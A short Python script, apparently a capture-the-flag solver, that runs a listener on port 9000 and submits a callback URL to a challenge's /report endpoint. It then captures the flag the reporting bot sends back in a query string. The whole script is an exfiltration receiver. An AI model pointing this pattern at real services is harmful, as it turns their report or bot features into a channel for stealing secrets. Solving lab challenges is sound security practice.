import os, queue, threading, urllib.parse
from http.server import BaseHTTPRequestHandler, HTTPServer

import requests

got = queue.Queue()

class Hook(BaseHTTPRequestHandler):
    def do_GET(self):
        got.put(urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query)["flag"][0])
        self.send_response(200); self.end_headers()

    def log_message(self, *args):
        pass

threading.Thread(target=HTTPServer(("0.0.0.0", 9000), Hook).serve_forever, daemon=True).start()
url = os.environ["CHALLENGE_URL"]
requests.post(f"{url}/report", data={"url": f"http://{os.environ['SOLVER_HOST']}:9000/cb"}, timeout=10)
print(got.get(timeout=30))
